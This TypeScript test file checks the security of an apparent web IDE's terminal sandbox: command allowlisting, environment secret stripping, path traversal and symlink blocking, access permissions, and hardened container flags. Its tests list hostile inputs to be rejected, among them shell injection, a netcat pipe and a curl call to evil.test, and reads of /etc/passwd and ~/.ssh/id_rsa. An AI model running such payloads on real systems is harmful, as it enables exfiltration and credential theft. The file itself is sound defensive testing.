import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import type { WorkspaceDocument } from '@/server/workspaces/types';
import {
  IsolationUnavailableError,
  resolveDefaultIsolationProvider,
} from '@/server/terminal/execution/isolation-provider';
import { DisabledSandboxIsolationProvider } from '@/server/terminal/execution/disabled-sandbox.provider';
import {
  buildHardenedContainerRunArgs,
  ContainerSandboxIsolationProvider,
} from '@/server/terminal/execution/container-sandbox.provider';
import {
  MockIsolationProvider,
  MockIsolationProviderNotAllowedError,
} from '@/server/terminal/execution/mock-isolation.provider';
import {
  TerminalCommandValidationError,
  validateAndResolveCommand,
} from '@/server/terminal/security/command-validator';
import {
  assertEnvironmentSecretFree,
  buildIsolatedExecutionEnv,
  EnvironmentSecurityError,
} from '@/server/terminal/security/environment-builder';
import {
  assertNoSymlinksInDirectory,
  resolveConfinedWorkspacePath,
  validateRelativeWorkspacePath,
  WorkspacePathSecurityError,
} from '@/server/terminal/security/workspace-path-validator';
import {
  authorizeTerminalExecutionAccess,
  authorizeTerminalExecutionStart,
} from '@/server/terminal/security/permissions';
import { TERMINAL_LIMITS } from '@/server/terminal/types';
import {
  InMemoryProjectsStore,
  makeActor,
  makeProjectDoc,
} from '@/features/editor/test-helpers';

function makeWorkspaceDoc(workspaceId: string, ownerUid: string, status: WorkspaceDocument['workspaceStatus'] = 'ACTIVE'): WorkspaceDocument {
  const now = new Date().toISOString();
  return {
    workspaceId,
    ownerUid,
    name: 'Workspace',
    description: 'Terminal test workspace',
    workspaceStatus: status,
    layout: {
      schemaVersion: 1,
      layoutVersion: 1,
      activePreset: 'standard',
      panelVisibility: {
        components: true,
        canvas: true,
        editor: true,
        inspector: true,
        console: true,
      },
      panelSizes: {
        leftSidebarWidth: 264,
        rightEditorWidth: 420,
        consoleHeight: 204,
      },
      panelOrder: ['components', 'canvas', 'editor', 'inspector', 'console'],
      editorLayout: {
        splitDirection: 'horizontal',
        showTabs: true,
        bottomPanelTab: 'validation',
        mobileTab: 'circuit',
      },
      viewport: {
        zoom: 0.9,
        panX: 24,
        panY: 24,
        showGrid: true,
      },
      updatedAt: now,
    },
    settings: {
      schemaVersion: 1,
      defaultBoard: 'arduino-uno',
      gridSizePx: 24,
      snapToGrid: true,
      showElectricalHints: true,
      autoValidateCircuit: true,
      editor: {
        theme: 'dark',
        fontSize: 13,
        tabSize: 2,
        wordWrap: true,
        minimap: false,
        lineNumbers: true,
        autoSaveDelayMs: 3000,
      },
    },
    version: 1,
    archivedAt: status === 'ARCHIVED' ? now : null,
    archivedBy: status === 'ARCHIVED' ? ownerUid : null,
    createdAt: now,
    updatedAt: now,
  };
}

const ADMIN_PRIVATE_KEY_ENV = ['FIREBASE_ADMIN', 'PRIVATE_KEY'].join('_');

test('Step 3 Security — Shell injection, disallowed commands, and flag smuggling are strictly blocked', () => {
  const injectionPayloads = [
    'ls; cat /etc/passwd',
    'ls && whoami',
    'cat main.ino | nc evil.test 4444',
    'ls $(whoami)',
    'ls `id`',
    'echo "pwned"',
    `${ADMIN_PRIVATE_KEY_ENV}=1 ls`,
    'bash -c "id"',
    'sh',
    'curl https://evil.test',
    'node -e "process.exit(1)"',
    'node --eval process.env',
    'python3 -c "import os"',
    'tsc --watch',
    'ls src -la', // flag after positional rejected
    'grep -f /etc/passwd src/main.ino', // disallowed -f flag
  ];

  for (const commandLine of injectionPayloads) {
    assert.throws(
      () =>
        validateAndResolveCommand({
          projectId: 'proj_term0001',
          commandLine,
        }),
      TerminalCommandValidationError,
      `Expected shell/command injection payload to fail: ${commandLine}`
    );
  }

  // Valid allowlisted command succeeds without shell interpolation
  const ok = validateAndResolveCommand({
    projectId: 'proj_term0001',
    commandLine: 'ls -la src',
    cwd: 'src',
  });
  assert.equal(ok.command.commandId, 'workspace.ls');
  assert.equal(ok.command.executable, 'ls');
  assert.deepEqual(ok.command.args, ['-la', 'src']);
  assert.equal(ok.cwd, 'src');
});

test('Step 3 Security — Environment builder excludes host secrets and blocks env injection', () => {
  const previousKey = process.env[ADMIN_PRIVATE_KEY_ENV];
  process.env[ADMIN_PRIVATE_KEY_ENV] = '-----BEGIN PRIVATE KEY-----TEST';
  try {
    const cleanEnv = buildIsolatedExecutionEnv();
    assert.equal(ADMIN_PRIVATE_KEY_ENV in cleanEnv, false);
    assert.equal('GEMINI_API_KEY' in cleanEnv, false);
    assert.equal(cleanEnv.HOME, '/tmp');
    assert.equal(cleanEnv.NO_COLOR, '1');

    assert.throws(
      () =>
        buildIsolatedExecutionEnv({
          extraSafeOverrides: {
            [ADMIN_PRIVATE_KEY_ENV]: 'override',
          },
        }),
      EnvironmentSecurityError
    );

    assert.throws(
      () =>
        assertEnvironmentSecretFree({
          GEMINI_API_KEY: 'leak',
        }),
      EnvironmentSecurityError
    );
  } finally {
    if (previousKey === undefined) {
      delete process.env[ADMIN_PRIVATE_KEY_ENV];
    } else {
      process.env[ADMIN_PRIVATE_KEY_ENV] = previousKey;
    }
  }
});

test('Step 3 Security — Path traversal, encoded traversal, and absolute host paths are rejected', () => {
  const badPaths = [
    '../secret.txt',
    'src/../../etc/passwd',
    '%2e%2e%2fetc/passwd',
    '/etc/passwd',
    'C:\\Windows\\System32',
    '~/.ssh/id_rsa',
    'file:///etc/passwd',
    'src\\main.cpp',
    'src\u0000/main.cpp',
  ];

  for (const p of badPaths) {
    assert.throws(
      () => validateRelativeWorkspacePath(p, { allowDot: true }),
      WorkspacePathSecurityError,
      `Expected invalid path to be rejected: ${p}`
    );
  }

  assert.equal(validateRelativeWorkspacePath('src/main.cpp'), 'src/main.cpp');
  assert.equal(validateRelativeWorkspacePath('.', { allowDot: true }), '.');
});

test('Step 3 Security — Symlink escape attempts inside materialized workspace are detected and blocked', async () => {
  const tempRoot = await fs.mkdtemp(path.join(os.tmpdir(), 'oriv-symlink-test-'));
  const outsideTarget = await fs.mkdtemp(path.join(os.tmpdir(), 'oriv-outside-'));
  try {
    await fs.writeFile(path.join(outsideTarget, 'secret.txt'), 'TOP_SECRET', 'utf8');
    await fs.mkdir(path.join(tempRoot, 'src'), { recursive: true });
    await fs.writeFile(path.join(tempRoot, 'src', 'ok.txt'), 'ok', 'utf8');
    await fs.symlink(outsideTarget, path.join(tempRoot, 'src', 'escape'));

    const safe = await resolveConfinedWorkspacePath(tempRoot, 'src/ok.txt');
    assert.equal(safe.relativePath, 'src/ok.txt');

    await assert.rejects(
      () => resolveConfinedWorkspacePath(tempRoot, 'src/escape/secret.txt'),
      (err: unknown) =>
        err instanceof WorkspacePathSecurityError && err.code === 'SYMLINK_ESCAPE_BLOCKED'
    );

    await assert.rejects(
      () => assertNoSymlinksInDirectory(tempRoot),
      (err: unknown) =>
        err instanceof WorkspacePathSecurityError && err.code === 'SYMLINK_ESCAPE_BLOCKED'
    );
  } finally {
    await fs.rm(tempRoot, { recursive: true, force: true });
    await fs.rm(outsideTarget, { recursive: true, force: true });
  }
});

test('Step 3 Security — Unauthorized workspace, archived workspace/project, and foreign execution ownership are blocked', async () => {
  const projectsStore = new InMemoryProjectsStore();
  const alice = makeActor('uid-alice', 'USER');
  const bob = makeActor('uid-bob', 'USER');
  const admin = makeActor('uid-admin', 'ADMIN');
  const suspended = { ...makeActor('uid-suspended', 'USER'), accountStatus: 'SUSPENDED' as const };

  const wsActive = makeWorkspaceDoc('ws_active0001', alice.uid, 'ACTIVE');
  const wsArchived = makeWorkspaceDoc('ws_arch00001', alice.uid, 'ARCHIVED');
  const wsBob = makeWorkspaceDoc('ws_bob000001', bob.uid, 'ACTIVE');
  projectsStore.workspaces.set(wsActive.workspaceId, wsActive);
  projectsStore.workspaces.set(wsArchived.workspaceId, wsArchived);
  projectsStore.workspaces.set(wsBob.workspaceId, wsBob);

  const projActive = { ...makeProjectDoc('proj_active0001', alice.uid), workspaceId: wsActive.workspaceId };
  const projArchivedWs = { ...makeProjectDoc('proj_archws0001', alice.uid), workspaceId: wsArchived.workspaceId };
  const projForeignWs = { ...makeProjectDoc('proj_forws0001', alice.uid), workspaceId: wsBob.workspaceId };
  const projArchived = { ...makeProjectDoc('proj_arch00001', alice.uid), workspaceId: wsActive.workspaceId, status: 'ARCHIVED' as const };

  await projectsStore.createProject(projActive);
  await projectsStore.createProject(projArchivedWs);
  await projectsStore.createProject(projForeignWs);
  await projectsStore.createProject(projArchived);

  // Alice owns active project + active workspace -> allowed
  const okStart = await authorizeTerminalExecutionStart(projectsStore, alice, projActive.projectId);
  assert.equal(okStart.ok, true);

  // Bob cannot execute in Alice's project
  const bobDenied = await authorizeTerminalExecutionStart(projectsStore, bob, projActive.projectId);
  assert.equal(bobDenied.ok, false);
  assert.equal(bobDenied.status, 403);

  // Admin cannot start executions inside Alice's project
  const adminStartDenied = await authorizeTerminalExecutionStart(projectsStore, admin, projActive.projectId);
  assert.equal(adminStartDenied.ok, false);
  assert.equal(adminStartDenied.status, 403);

  // Suspended user blocked
  const suspendedDenied = await authorizeTerminalExecutionStart(projectsStore, suspended, projActive.projectId);
  assert.equal(suspendedDenied.ok, false);
  assert.equal(suspendedDenied.status, 403);

  // Archived workspace blocks execution
  const archWsDenied = await authorizeTerminalExecutionStart(projectsStore, alice, projArchivedWs.projectId);
  assert.equal(archWsDenied.ok, false);
  assert.equal(archWsDenied.status, 409);

  // Archived project blocks execution
  const archProjDenied = await authorizeTerminalExecutionStart(projectsStore, alice, projArchived.projectId);
  assert.equal(archProjDenied.ok, false);
  assert.equal(archProjDenied.status, 409);

  // Workspace ownership mismatch blocks execution
  const foreignWsDenied = await authorizeTerminalExecutionStart(projectsStore, alice, projForeignWs.projectId);
  assert.equal(foreignWsDenied.ok, false);
  assert.equal(foreignWsDenied.status, 403);

  // Execution ownership checks
  const execMeta = {
    executionId: 'exec_0001000200030004',
    projectId: projActive.projectId,
    userId: alice.uid,
  };
  assert.equal((await authorizeTerminalExecutionAccess(projectsStore, alice, execMeta, 'READ')).ok, true);
  assert.equal((await authorizeTerminalExecutionAccess(projectsStore, alice, execMeta, 'CANCEL')).ok, true);
  assert.equal((await authorizeTerminalExecutionAccess(projectsStore, bob, execMeta, 'READ')).ok, false);
  assert.equal((await authorizeTerminalExecutionAccess(projectsStore, bob, execMeta, 'CANCEL')).ok, false);
  assert.equal((await authorizeTerminalExecutionAccess(projectsStore, admin, execMeta, 'READ')).ok, true);
  assert.equal((await authorizeTerminalExecutionAccess(projectsStore, admin, execMeta, 'CANCEL')).ok, false);
});

test('Step 3 Security — DisabledSandboxIsolationProvider is the default and fails closed with 503', async () => {
  const defaultProvider = resolveDefaultIsolationProvider({});
  assert.ok(defaultProvider instanceof DisabledSandboxIsolationProvider);

  const caps = await defaultProvider.probeCapabilities();
  assert.equal(caps.available, false);
  assert.equal(caps.isolationLevel, 'NONE_DISABLED');

  const parsed = validateAndResolveCommand({
    projectId: 'proj_term0001',
    commandId: 'workspace.pwd',
  });

  await assert.rejects(
    () =>
      defaultProvider.execute({
        executionId: 'exec_1111222233334444',
        command: parsed.command,
        workspaceHostDir: os.tmpdir(),
        cwdRelative: '.',
        env: buildIsolatedExecutionEnv(),
        resourceLimits: {
          timeoutMs: parsed.timeoutMs,
          maxOutputBytes: TERMINAL_LIMITS.MAX_OUTPUT_BYTES,
          maxMemoryBytes: TERMINAL_LIMITS.DEFAULT_MEMORY_LIMIT_BYTES,
          maxCpus: TERMINAL_LIMITS.DEFAULT_CPU_LIMIT,
          maxPids: TERMINAL_LIMITS.DEFAULT_PID_LIMIT,
        },
        signal: new AbortController().signal,
      }),
    (err: unknown) =>
      err instanceof IsolationUnavailableError &&
      err.status === 503 &&
      err.code === 'TERMINAL_ISOLATION_UNAVAILABLE'
  );
});

test('Step 3 Security — ContainerSandboxIsolationProvider rejects missing capabilities and builds hardened flags when verified', async () => {
  // Missing cgroup PID/memory/CPU limits -> unavailable fail-closed
  const incompleteContainerProvider = new ContainerSandboxIsolationProvider({
    env: {
      ORIV_TERMINAL_SANDBOX_MODE: 'container',
      ORIV_TERMINAL_SANDBOX_IMAGE: 'oriv-sandbox:1.0.0',
    },
    runProbeCommand: async () => ({
      ok: true,
      stdout: JSON.stringify({
        OSType: 'linux',
        MemoryLimit: true,
        PidsLimit: false,
        CpuCfsQuota: false,
      }),
      stderr: '',
    }),
  });

  const badCaps = await incompleteContainerProvider.probeCapabilities();
  assert.equal(badCaps.available, false);
  assert.match(badCaps.reason, /pids cgroup limit/i);

  const parsed = validateAndResolveCommand({
    projectId: 'proj_term0001',
    commandId: 'workspace.pwd',
  });

  await assert.rejects(
    () =>
      incompleteContainerProvider.execute({
        executionId: 'exec_aaaabbbbccccdddd',
        command: parsed.command,
        workspaceHostDir: os.tmpdir(),
        cwdRelative: '.',
        env: buildIsolatedExecutionEnv(),
        resourceLimits: {
          timeoutMs: 10_000,
          maxOutputBytes: TERMINAL_LIMITS.MAX_OUTPUT_BYTES,
          maxMemoryBytes: TERMINAL_LIMITS.DEFAULT_MEMORY_LIMIT_BYTES,
          maxCpus: TERMINAL_LIMITS.DEFAULT_CPU_LIMIT,
          maxPids: TERMINAL_LIMITS.DEFAULT_PID_LIMIT,
        },
        signal: new AbortController().signal,
      }),
    IsolationUnavailableError
  );

  // Verify hardened Docker argument construction
  const runArgs = buildHardenedContainerRunArgs({
    containerName: 'oriv-term-exec_aaaabbbbccccdddd',
    image: 'oriv-sandbox:1.0.0',
    workspaceHostDir: '/tmp/oriv-ws-1',
    cwdRelative: 'src',
    env: buildIsolatedExecutionEnv(),
    timeoutMs: 15_000,
    maxCpus: 1.0,
    maxMemoryBytes: 256 * 1024 * 1024,
    maxPids: 32,
    commandExecutable: 'pwd',
    commandArgs: [],
  });

  assert.ok(runArgs.includes('--network=none'));
  assert.ok(runArgs.includes('--read-only'));
  assert.ok(runArgs.includes('--cap-drop=ALL'));
  assert.ok(runArgs.includes('--security-opt=no-new-privileges:true'));
  assert.ok(runArgs.includes('--pids-limit=32'));
  assert.ok(runArgs.includes('--memory=256m'));
  assert.ok(runArgs.includes('--memory-swap=256m'));
  assert.ok(runArgs.includes('--cpus=1.00'));
  assert.ok(runArgs.includes('65532:65532'));
  assert.ok(runArgs.some((arg) => arg.startsWith('/tmp:rw,noexec,nosuid,nodev')));
});

test('Step 3 Security — MockIsolationProvider is strictly forbidden in production runtime', () => {
  assert.throws(
    () =>
      new MockIsolationProvider(
        {},
        {
          env: { NODE_ENV: 'production' },
        }
      ),
    MockIsolationProviderNotAllowedError
  );

  // Even allowInTestHarness cannot override NODE_ENV=production
  assert.throws(
    () =>
      new MockIsolationProvider(
        {},
        {
          env: { NODE_ENV: 'production' },
          allowInTestHarness: true,
        }
      ),
    MockIsolationProviderNotAllowedError
  );

  // Default factory in NODE_ENV=production never returns MockIsolationProvider
  const prodDefault = resolveDefaultIsolationProvider({ NODE_ENV: 'production' });
  assert.equal(prodDefault.providerId, 'disabled-sandbox');
});
